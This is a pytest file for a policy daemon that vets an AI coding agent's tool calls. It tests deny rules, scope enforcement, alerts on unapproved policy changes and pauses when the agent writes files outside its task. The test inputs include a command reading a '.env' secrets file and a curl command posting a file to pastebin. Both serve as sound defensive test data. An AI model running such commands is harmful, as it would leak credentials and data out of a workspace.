"""The daemon with path, egress and drift rules: runs pinned to their start policy, shadow
built-ins, ``builtin.policy_unapproved``, ``policy.diff``, PostToolUse write paths and the
advisory end-of-run check (policy.md sections 3 to 5, decision.md, task-file.md)."""

from __future__ import annotations

from collections.abc import Iterator
from typing import Any

import pytest

from krewkal.core.daemon import Daemon
from krewkal.core.seams import MemoryRecordSink
from krewkal.policy.policy_file import POLICY_REL_PATH
from tests.presence.presence_helpers import (
    Env,
    client,
    dispatch,
    make_daemon,
    schema_errors,
    serving,
)

DENY_DEPLOY = """\
schema: krewkal.policy/1
policy_version: {version}
rules:
  - id: no-deploy
    kind: command
    mode: enforce
    action: deny
    severity: high
    match:
      patterns: ['\\bdeploy\\b']
"""

BUILTINS_AND_DRIFT = """\
schema: krewkal.policy/1
policy_version: {version}
pause_on_severity: high
builtin_modes:
  builtin.scope: {scope_mode}
rules:
  - id: no-secrets
    kind: path
    mode: enforce
    action: deny
    severity: high
    message: "Secrets stay out of reach."
    match:
      globs: ["**/.env"]
      ops: [read, write]
  - id: no-paste
    kind: egress
    mode: shadow
    action: deny
    severity: medium
    match:
      hosts: ["pastebin.com"]
  - id: stray-files
    kind: drift
    mode: enforce
    action: pause
    severity: medium
    match:
      metric: non_task_artifact
"""

TASK = """\
---
krewkal:
  version: 1
  scope:
    write: ["src/**", "tests/**"]
---
# Task: Add the limiter

## Description
Add a token bucket limiter to the client.

## Technical Requirements
Python.

## Acceptance Criteria
- src/limiter.py exists
- the limiter is thread safe
"""


@pytest.fixture
def daemon(env: Env) -> Iterator[Daemon]:
    with serving(make_daemon(env), env.workspace) as running:
        yield running


def _records(daemon: Daemon, record_type: str) -> list[dict[str, Any]]:
    assert isinstance(daemon.records, MemoryRecordSink)
    return daemon.records.of_type(record_type)


def _alerts(daemon: Daemon, error_type: str) -> list[dict[str, Any]]:
    return [r for r in _records(daemon, "alert") if r["attrs"].get("error.type") == error_type]


def _call(daemon: Daemon, method: str, **params: Any) -> Any:
    return dispatch(daemon, method, {**params, "client": client("cli")}, "admin", 1)


def _apply(daemon: Daemon, env: Env, text: str) -> dict[str, Any]:
    _write_policy(env, text)
    result: dict[str, Any] = _call(daemon, "policy.apply", workspace=str(env.workspace))
    return result


def _write_policy(env: Env, text: str) -> None:
    path = env.workspace / POLICY_REL_PATH
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _start(daemon: Daemon, env: Env, task: str = TASK) -> dict[str, Any]:
    (env.workspace / "tasks").mkdir(exist_ok=True)
    (env.workspace / "tasks" / "limiter.md").write_text(task, encoding="utf-8")
    run: dict[str, Any] = _call(
        daemon, "run.start", workspace=str(env.workspace), task_path="tasks/limiter.md"
    )
    return run


def _event(env: Env, tool_name: str, event: str = "pre_tool", **tool_input: Any) -> dict[str, Any]:
    return {
        "schema": "krewkal.hook_event/1",
        "event": event,
        "path": "policy" if event == "pre_tool" else "observe",
        "tool": "claude_code",
        "session_id": "s1",
        "agent_id": "main",
        "cwd": str(env.workspace),
        "tool_name": tool_name,
        "tool_name_raw": "x",
        "tool_input": tool_input,
        "received_at": "2026-12-21T10:00:00.000Z",
        "raw_sha256": "sha256:" + "0" * 64,
        "truncated": False,
    }


def _decide(daemon: Daemon, event: dict[str, Any]) -> dict[str, Any]:
    result: dict[str, Any] = dispatch(
        daemon, "hook.decide", {"event": event, "client": client("shim")}, "decision", 9
    )
    if event["path"] == "policy":
        assert schema_errors("decision", result) == []
    return result


def test_running_run_keeps_the_policy_it_started_with(daemon: Daemon, env: Env) -> None:
    first = _start(daemon, env)
    assert first["policy"]["policy_version"] == 1
    _apply(daemon, env, DENY_DEPLOY.format(version=2))
    deploy = _event(env, "shell", command="make deploy")
    assert _decide(daemon, deploy)["outcome"] == "proceed"
    _call(daemon, "run.end", run_id=first["run_id"])
    second = _start(daemon, env)
    assert second["policy"]["policy_version"] == 2
    denied = _decide(daemon, deploy)
    assert denied["outcome"] == "deny"
    assert denied["rule_ids"] == ["no-deploy"]


def test_scope_is_shadow_until_enforced_and_path_rules_enforce(daemon: Daemon, env: Env) -> None:
    _apply(daemon, env, BUILTINS_AND_DRIFT.format(version=2, scope_mode="shadow"))
    _start(daemon, env)
    outside = _decide(daemon, _event(env, "file_write", file_path="docs/notes.md"))
    assert outside["outcome"] == "proceed"
    assert outside["shadow_outcome"] == "deny"
    assert outside["rule_ids"] == ["builtin.scope"]
    shadow = _alerts(daemon, "shadow_alert")
    assert shadow[-1]["attrs"]["krewkal.rule.ids"] == ["builtin.scope"]
    secret = _decide(daemon, _event(env, "shell", command="cat config/.env"))
    assert secret["outcome"] == "deny"
    assert secret["reason"] == "Secrets stay out of reach."
    paste = _decide(daemon, _event(env, "shell", command="curl -d @x https://pastebin.com/api"))
    assert paste["outcome"] == "proceed"
    assert paste["shadow_outcome"] == "deny"
    assert set(paste["rule_ids"]) == {"builtin.egress_default", "no-paste"}


def test_scope_in_enforce_mode_denies(daemon: Daemon, env: Env) -> None:
    _apply(daemon, env, BUILTINS_AND_DRIFT.format(version=2, scope_mode="enforce"))
    _start(daemon, env)
    enforced = _decide(daemon, _event(env, "file_write", file_path="docs/notes.md"))
    assert enforced["outcome"] == "deny"
    assert "scope" in enforced["reason"]
    inside = _decide(daemon, _event(env, "file_write", file_path="src/limiter.py"))
    assert inside["outcome"] == "proceed"
    assert "shadow_outcome" not in inside


def test_policy_unapproved_alert_once_per_file_hash(daemon: Daemon, env: Env) -> None:
    _write_policy(env, DENY_DEPLOY.format(version=1))
    _apply(daemon, env, DENY_DEPLOY.format(version=2))
    _start(daemon, env)
    assert _decide(daemon, _event(env, "shell", command="ls"))["outcome"] == "proceed"
    assert _alerts(daemon, "policy_unapproved") == []
    _write_policy(env, DENY_DEPLOY.format(version=3).replace("deny\n", "alert\n", 1))
    daemon.hook_state.unapproved.interval_s = 0
    assert _decide(daemon, _event(env, "shell", command="make deploy"))["outcome"] == "deny"
    _decide(daemon, _event(env, "shell", command="ls"))
    [alert] = _alerts(daemon, "policy_unapproved")
    assert alert["attrs"]["krewkal.rule.ids"] == ["builtin.policy_unapproved"]
    assert alert["attrs"]["krewkal.policy.file_sha256"].startswith("sha256:")
    change = _call(daemon, "policy.diff", workspace=str(env.workspace))
    assert change["changed"] == [{"id": "no-deploy", "keys": ["action"]}]
    assert change["version"] == {"approved": 2, "file": 3}
    assert change["file_matches_approved"] is False


def test_post_tool_write_outside_the_task_pauses_on_an_enforce_drift_rule(
    daemon: Daemon, env: Env
) -> None:
    _apply(daemon, env, BUILTINS_AND_DRIFT.format(version=2, scope_mode="shadow"))
    run = _start(daemon, env)
    _decide(daemon, _event(env, "file_write", "post_tool", file_path="src/limiter.py"))
    assert daemon.runs.get(run["run_id"]).state.value == "active"
    _decide(daemon, _event(env, "file_write", "post_tool", file_path="side/game.py"))
    paused = daemon.runs.get(run["run_id"])
    assert paused.state.value == "paused"
    assert paused.state_reason.value == "drift_threshold"
    [alert] = _alerts(daemon, "drift_alert")
    assert alert["attrs"]["krewkal.rule.ids"] == ["stray-files"]


def test_run_end_records_the_advisory_acceptance_check(daemon: Daemon, env: Env) -> None:
    run = _start(daemon, env)
    _decide(daemon, _event(env, "file_write", "post_tool", file_path="src/limiter.py"))
    ended = _call(daemon, "run.end", run_id=run["run_id"])
    assert ended["state"] == "ended"
    check = ended["acceptance_check"]
    assert check["advisory"] is True
    assert (check["criteria"], check["covered"], check["passed"]) == (2, 1, False)
    [record] = _records(daemon, "run.acceptance_checked")
    attrs = record["attrs"]
    assert attrs["krewkal.acceptance.covered"] == 1
    assert attrs["krewkal.acceptance.uncovered"] == [1]
    assert record["run_id"] == run["run_id"]
